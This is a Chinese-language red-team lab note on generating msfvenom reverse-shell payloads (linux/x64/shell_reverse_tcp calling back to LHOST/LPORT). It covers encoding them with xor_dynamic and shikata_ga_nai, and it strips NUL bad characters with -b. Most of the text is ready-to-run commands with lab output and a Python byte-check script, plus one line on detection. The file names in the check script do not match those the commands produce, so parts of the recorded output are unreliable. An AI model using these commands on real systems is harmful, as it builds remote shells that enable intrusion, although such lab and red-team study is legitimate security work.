# msfvenom 编码与 badchars（R-MSF-11）

- 适用系统与版本：Linux；实测 msfvenom（Metasploit Framework 6.5.7-dev）。
- 前提：已有一条可用的原始载荷。
- 占位符：`<LHOST>`、`<LPORT>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run3.txt` 第 107–132 行）。

## 指定编码器与迭代

```bash
# -e 指定编码器；-i 迭代次数；x64 平台可选编码器见 msfvenom -l encoders
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -e x64/xor_dynamic -o enc.raw
```

实测输出：

```text
x64/xor_dynamic chosen with final size 194
Payload size: 194 bytes
Saved as: enc.raw
```

判读：原始 44 字节被编码到 194 字节——编码不是压缩，体积会涨；`x64/xor_dynamic` 带动态密钥，能去 NULL 字节。

## 自动避开坏字符

```bash
# -b 指定禁止出现的字节；未指定 -e 时 msfvenom 自动挑编码器
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -b '\x00' -o nb.raw
```

实测输出：

```text
x64/xor chosen with final size 87
Payload size: 87 bytes
Saved as: nb.raw
```

## 坏字符实际检查

```bash
# 用 python 统计每种载荷是否含 NUL；不要只信命令输出
python3 - <<'PY'
for f in ['exec.raw','exec_xor.raw','exec_nb.raw','exec_small.raw']:
    d = open(f,'rb').read()
    print(f, len(d), 'nul' if 0 in d else 'no-nul')
PY
```

实测输出：

```text
exec.raw 44 nul
exec_xor.raw 194 no-nul
exec_nb.raw 87 no-nul
exec_small.raw 44 nul
```

判读：`--smallest` 生成 44 字节载荷仍含 NUL——最小体积优先于坏字符，指定 `-b` 时不要同时用 `--smallest` 还指望避开坏字符。

## 编码器与载荷架构不匹配

```bash
# 给 x64 载荷套 x86 编码器仍会生成，但结果不保证可用
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -e x86/shikata_ga_nai -o mixed.raw
```

实测输出：

```text
x86/shikata_ga_nai chosen with final size 71
Payload size: 71 bytes
```

判读：msfvenom 不阻止跨架构编码器，只给出 `chosen with final size`；遇到这类结果应换同架构编码器或直接验证执行。

## 失败输出与下一分支

- 编码后仍含坏字符：换 `-e` 或用 `-b` 再跑编码器，并重新用脚本扫描。
- `chosen with final size` 但体积异常（如 71 字节）或架构不匹配：换对应架构编码器。

## 对应检测观测

- 编码改变字节特征但不消除行为特征；检测看内存权限与行为，不只看静态字节。

## 来源与许可

- 实测来自 MSF 6.5.7-dev（BSD）。
